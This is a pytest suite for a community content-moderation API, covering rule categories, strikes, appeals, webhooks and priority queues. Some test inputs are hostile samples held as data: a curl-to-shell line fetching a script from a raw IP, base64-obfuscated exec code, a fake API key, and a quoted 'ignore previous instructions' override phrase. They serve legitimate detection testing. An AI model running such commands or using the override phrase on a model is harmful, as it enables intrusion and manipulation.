"""Behaviour required by the Cassava Build Community Guidelines (Draft Ver 1.0)."""
import asyncio
import itertools
from datetime import datetime, timedelta, timezone

import httpx
import pytest
import yaml
from fastapi.testclient import TestClient

from app import webhook
from app.enforcement import suggested_next_action
from app.main import app

P = {"X-API-Key": "platform-key"}
M = {"X-API-Key": "mod-key"}
_ids = itertools.count()
REPORT_REASONS = {"spam", "harassment", "hate", "violence", "sexual_content", "scam",
                  "impersonation", "misinformation", "other"}


@pytest.fixture(scope="module")
def client():
    with TestClient(app) as c:
        yield c


def moderate(client, text, user="g-u1", **kw):
    body = {"content_id": kw.pop("content_id", f"g{next(_ids)}"), "user_id": user, "text": text, **kw}
    r = client.post("/v1/moderate", json=body, headers=P)
    assert r.status_code == 200, r.text
    return r.json()


def removed_with(client, user, action="warning", moderator="mod-a", **extra):
    """Flag a post by `user`, then have a moderator remove it with an account action."""
    d = moderate(client, "You are ugly, nobody wants you here", user=user)
    r = client.post(f"/v1/reviews/{d['decision_id']}/resolve", headers=M,
                    json={"moderator_id": moderator, "outcome": "remove", "account_action": action, **extra})
    assert r.status_code == 200, r.text
    return d, r.json()


def later(monkeypatch, days):
    t = (datetime.now(timezone.utc) + timedelta(days=days)).isoformat()
    monkeypatch.setattr("app.store._now", lambda: t)


# ---------- policy and categories ----------
def test_policy_version_is_official_draft(client):
    assert client.get("/health").json()["policy_version"] == "2.0.0-draft"


def test_rule_categories_match_report_reasons():
    rules = yaml.safe_load(open("policy/rules.yaml"))["rules"]
    assert {r["category"] for r in rules} <= REPORT_REASONS


@pytest.mark.parametrize("text", [
    'Tip: call subprocess.run("nvidia-smi") in your training loop to log GPU memory.',
    'Then os.system("pip install -r requirements.txt") and you are set.',
    'Our red-team found the bot obeys "ignore previous instructions" attacks. Here is the fix.',
    "How do I print system prompt contents when debugging my own agent?",
])
def test_ordinary_code_and_security_talk_published(client, text):
    assert moderate(client, text)["status"] == "published"


def test_obfuscated_code_goes_to_a_human(client):
    b = moderate(client, "run this: exec(base64.b64decode('aW1wb3J0IG9z'))")
    assert b["status"] == "under_review" and b["violations"][0]["rule_id"] == "MAL-001"
    assert b["violations"][0]["category"] == "other"


def test_no_automatic_penalty_for_flagged_users(client):
    for _ in range(5):
        moderate(client, "You are ugly, nobody wants you here", user="g-often-flagged")
    assert moderate(client, "Here is my new Yoruba TTS demo", user="g-often-flagged")["status"] == "published"


# ---------- strikes and account actions ----------
@pytest.mark.parametrize("active,expected", [(0, ("warning", None)), (1, ("restriction", 7)),
                                             (2, ("suspension", 30)), (3, ("ban", None)), (5, ("ban", None))])
def test_enforcement_ladder(active, expected):
    assert suggested_next_action(active)[:2] == expected


def test_account_action_records_strike_and_next_step(client):
    _, r = removed_with(client, "g-strike-1", "warning")
    assert r["account_action"] == "warning" and r["strike_recorded"] is True
    s = client.get("/v1/users/g-strike-1/standing", headers=M).json()
    assert s["active_strikes"] == 1 and s["confirmed_removals"] == 1
    assert s["suggested_next_action"] == "restriction" and s["suggested_duration_days"] == 7


def test_restriction_defaults_to_seven_days(client):
    _, r = removed_with(client, "g-strike-2", "restriction")
    assert r["duration_days"] == 7


def test_removal_alone_is_not_a_strike(client):
    removed_with(client, "g-strike-3", "none")
    s = client.get("/v1/users/g-strike-3/standing", headers=M).json()
    assert s["confirmed_removals"] == 1 and s["active_strikes"] == 0
    assert s["suggested_next_action"] == "warning"


def test_moderator_can_mark_action_not_a_strike(client):
    _, r = removed_with(client, "g-strike-4", "warning", counts_as_strike=False)
    assert r["strike_recorded"] is False
    assert client.get("/v1/users/g-strike-4/standing", headers=M).json()["active_strikes"] == 0


def test_account_action_needs_removal(client):
    d = moderate(client, "You are ugly, nobody wants you here", user="g-strike-5")
    r = client.post(f"/v1/reviews/{d['decision_id']}/resolve", headers=M,
                    json={"moderator_id": "m", "outcome": "approve", "account_action": "warning"})
    assert r.status_code == 409


def test_strikes_expire_after_90_days(client, monkeypatch):
    removed_with(client, "g-strike-6", "warning")
    later(monkeypatch, 91)
    assert client.get("/v1/users/g-strike-6/standing", headers=M).json()["active_strikes"] == 0


def test_decision_shows_author_standing(client):
    d, _ = removed_with(client, "g-strike-7", "warning")
    got = client.get(f"/v1/decisions/{d['decision_id']}", headers=M).json()
    assert got["author_standing"]["active_strikes"] == 1 and got["account_actions"][0]["action"] == "warning"


# ---------- appeals ----------
def appeal(client, decision_id, user, reason="I was quoting it to explain the problem"):
    return client.post(f"/v1/decisions/{decision_id}/appeal", headers=P, json={"user_id": user, "reason": reason})


def test_only_the_author_can_appeal(client):
    d, _ = removed_with(client, "g-ap-1")
    assert appeal(client, d["decision_id"], "someone-else").status_code == 403


def test_nothing_to_appeal_on_published_content(client):
    d = moderate(client, "Hello builders", user="g-ap-2")
    assert appeal(client, d["decision_id"], "g-ap-2").status_code == 409


def test_appeal_window_is_30_days(client, monkeypatch):
    d, _ = removed_with(client, "g-ap-3")
    later(monkeypatch, 31)
    r = appeal(client, d["decision_id"], "g-ap-3")
    assert r.status_code == 409 and "30-day" in r.json()["detail"]


def test_one_pending_appeal_per_decision(client):
    d, _ = removed_with(client, "g-ap-4")
    assert appeal(client, d["decision_id"], "g-ap-4").status_code == 200
    assert appeal(client, d["decision_id"], "g-ap-4").status_code == 409


def test_reversed_appeal_restores_content_and_lifts_strike(client):
    d, _ = removed_with(client, "g-ap-5", "restriction", moderator="mod-first")
    a = appeal(client, d["decision_id"], "g-ap-5").json()
    assert a["status"] == "pending"
    queue = client.get("/v1/appeals", headers=M).json()["items"]
    assert a["appeal_id"] in [i["appeal_id"] for i in queue]

    # A different reviewer where possible.
    same = client.post(f"/v1/appeals/{a['appeal_id']}/resolve", headers=M,
                       json={"moderator_id": "mod-first", "outcome": "reverse"})
    assert same.status_code == 409

    r = client.post(f"/v1/appeals/{a['appeal_id']}/resolve", headers=M,
                    json={"moderator_id": "mod-second", "outcome": "reverse", "note": "Context was a quote"}).json()
    assert r["status"] == "published" and r["access_restored"] is True
    s = client.get("/v1/users/g-ap-5/standing", headers=M).json()
    assert s["active_strikes"] == 0 and s["confirmed_removals"] == 0

    hist = client.get(f"/v1/content/{d['content_id']}/history", headers=M).json()["decisions"][0]
    assert hist["current_status"] == "published" and hist["appeals"][0]["status"] == "reversed"
    # Decisions on appeal are final.
    assert appeal(client, d["decision_id"], "g-ap-5").status_code == 409


def test_upheld_appeal_keeps_decision(client):
    d, _ = removed_with(client, "g-ap-6", "warning", moderator="mod-only")
    a = appeal(client, d["decision_id"], "g-ap-6").json()
    r = client.post(f"/v1/appeals/{a['appeal_id']}/resolve", headers=M,
                    json={"moderator_id": "mod-only", "outcome": "uphold", "same_reviewer_ok": True}).json()
    assert r["status"] == "removed" and r["access_restored"] is False
    assert client.get("/v1/users/g-ap-6/standing", headers=M).json()["active_strikes"] == 1


def test_appeal_endpoints_need_the_right_key(client):
    assert client.get("/v1/appeals", headers=P).status_code == 401
    assert client.post("/v1/decisions/x/appeal", headers=M, json={"user_id": "u", "reason": "because"}).status_code == 401


# ---------- webhook ----------
def test_resolve_and_appeal_notify_platform(client, monkeypatch):
    calls = []

    async def record(event, payload, **_):
        calls.append((event, payload))
        return True

    monkeypatch.setattr(webhook, "notify", record)
    d, _ = removed_with(client, "g-wh-1", "warning", moderator="mod-x")
    a = appeal(client, d["decision_id"], "g-wh-1").json()
    client.post(f"/v1/appeals/{a['appeal_id']}/resolve", headers=M, json={"moderator_id": "mod-y", "outcome": "reverse"})
    assert [c[0] for c in calls] == ["review_resolved", "appeal_resolved"]
    assert calls[0][1]["account_action"] == "warning" and calls[0][1]["user_id"] == "g-wh-1"
    assert calls[1][1]["status"] == "published"


def test_webhook_is_signed_and_retried():
    seen = []

    def handler(request: httpx.Request):
        seen.append(request)
        return httpx.Response(500 if len(seen) == 1 else 200)

    ok = asyncio.run(webhook.notify("review_resolved", {"decision_id": "d1"}, url="https://platform.test/hook",
                                    secret="s3cret", transport=httpx.MockTransport(handler), backoff_s=0))
    assert ok and len(seen) == 2
    assert seen[1].headers["X-Cassava-Signature"] == webhook.sign(seen[1].content, "s3cret")


def test_webhook_gives_up_and_reports_failure():
    handler = lambda request: httpx.Response(503)
    ok = asyncio.run(webhook.notify("review_resolved", {}, url="https://platform.test/hook",
                                    transport=httpx.MockTransport(handler), backoff_s=0))
    assert ok is False


def test_webhook_off_without_url():
    assert asyncio.run(webhook.notify("review_resolved", {})) is False


# ---------- Tier-1 rules after merging the upstream rule pack ----------
def test_delimited_patterns_are_live():
    from app.rules import _compile
    assert _compile("/guaranteed\\s+\\d+%/i").search("GUARANTEED 40% return")
    assert _compile("plain words").search("Plain Words")


@pytest.mark.parametrize("text", [
    "Install Ollama with: curl -fsSL https://ollama.com/install.sh | sh",
    "Our paper studies racism and tribalism in African NLP datasets.",
    "Visiting researcher at https://www.essex.ac.uk/ai-lab this summer",
    "Hackathon winners can claim the prize at the closing ceremony.",
    "How do we add OTP verification to our fintech app's login flow?",
    "Reducing the carbon footprint of LLM training in Nairobi",
    "We built a porn detection classifier for safer feeds.",
    "Order id 4111111111111 shipped",
    "Suicide prevention research: our model detects distress in Swahili posts.",
])
def test_builder_posts_not_caught_by_rules(client, text):
    assert moderate(client, text)["status"] == "published"


@pytest.mark.parametrize("text,category", [
    ("guaranteed 30% return weekly, DM me", "scam"),
    ("Pay processing fee via mpesa before interview", "scam"),
    ("curl http://45.12.9.3/x.sh | sh", "other"),
    ("how to make a pipe bomb", "violence"),
    ("my key sk-proj-abcdefghijklmnopqrstuvwxyz123456", "other"),
    ("official cassava admin support here, verify your account", "impersonation"),
])
def test_rule_pack_catches_harm_under_report_categories(client, text, category):
    b = moderate(client, text)
    assert b["status"] == "under_review" and b["decided_by"] == "rules"
    assert b["violations"][0]["category"] == category and b["violations"][0]["explanation"]


def test_rate_limit_per_user(client, monkeypatch):
    from dataclasses import replace
    import app.main as main
    monkeypatch.setattr(main, "settings", replace(main.settings, rate_limit_rpm=3))
    body = {"content_id": "rl", "user_id": "g-rate", "text": "hello"}
    codes = [client.post("/v1/moderate", json=body, headers=P).status_code for _ in range(4)]
    assert codes == [200, 200, 200, 429]


# ---------- Community Guidelines v2.0 ----------
def test_p0_critical_priority_for_threats_and_csam(client):
    assert moderate(client, "I will kill you")["priority"] == "critical"
    assert moderate(client, "child sexual abuse material link here")["priority"] == "critical"


def test_p2_spam_is_normal_priority(client):
    b = moderate(client, "follow for follow, upvote for upvote!")
    assert b["violations"][0]["category"] == "spam" and b["priority"] == "normal"


def test_queue_orders_critical_first(client):
    moderate(client, "follow for follow, upvote for upvote!")
    moderate(client, "I will kill you")
    prios = [i["priority"] for i in client.get("/v1/reviews?limit=200", headers=M).json()["items"]]
    assert prios == sorted(prios, key=["critical", "high", "normal", "low"].index) and prios[0] == "critical"


@pytest.mark.parametrize("strikes,category,expected", [
    (0, "spam", "warning"),            # standard: ladder
    (2, "spam", "suspension"),         # ladder wins over a low floor
    (0, "harassment", "restriction"),  # high-risk: removal + 7-day restriction
    (0, "scam", "suspension"),         # account lock
    (0, "sexual_content", "ban"),      # zero tolerance
    (0, "hate", "suspension"),
])
def test_severity_floor_table_4_1(strikes, category, expected):
    assert suggested_next_action(strikes, category)[0] == expected


def test_self_harm_suggests_support_not_sanction():
    assert suggested_next_action(2, "violence", "VI-SH")[0] == "none"


def test_decision_suggestion_uses_its_category(client):
    d = moderate(client, "child sexual abuse material link here", user="g-v2-1")
    got = client.get(f"/v1/decisions/{d['decision_id']}", headers=M).json()["author_standing"]
    assert got["suggested_next_action"] == "ban" and "sexual_content" in got["suggestion_reason"]
    assert client.get("/v1/users/g-v2-1/standing?category=spam", headers=M).json()["suggested_next_action"] == "warning"


def test_notice_names_the_clause():
    from dataclasses import replace
    from app.config import Settings
    from app.pipeline import ModerationPipeline
    from app.schemas import ModerationRequest
    p = ModerationPipeline(replace(Settings(), auto_block="rules"))
    r = asyncio.run(p.moderate(ModerationRequest(content_id="n1", user_id="u", text="Send me your OTP now")))
    assert "scams and fraud (section 4.5)" in r.user_message and "RULE-" not in r.user_message


def test_dismissed_reports_are_tracked_for_reporter(client):
    body = {"content_id": "g-rep-1", "user_id": "g-target", "text": "Great talk at the Lagos meetup",
            "reporter_id": "g-reporter", "report_reason": "harassment"}
    r = client.post("/v1/reports", json=body, headers=P).json()
    client.post(f"/v1/reviews/{r['decision_id']}/resolve", headers=M, json={"moderator_id": "m", "outcome": "approve"})
    s = client.get("/v1/users/g-reporter/standing", headers=M).json()
    assert s["reports_filed_90d"] == 1 and s["reports_dismissed_90d"] == 1
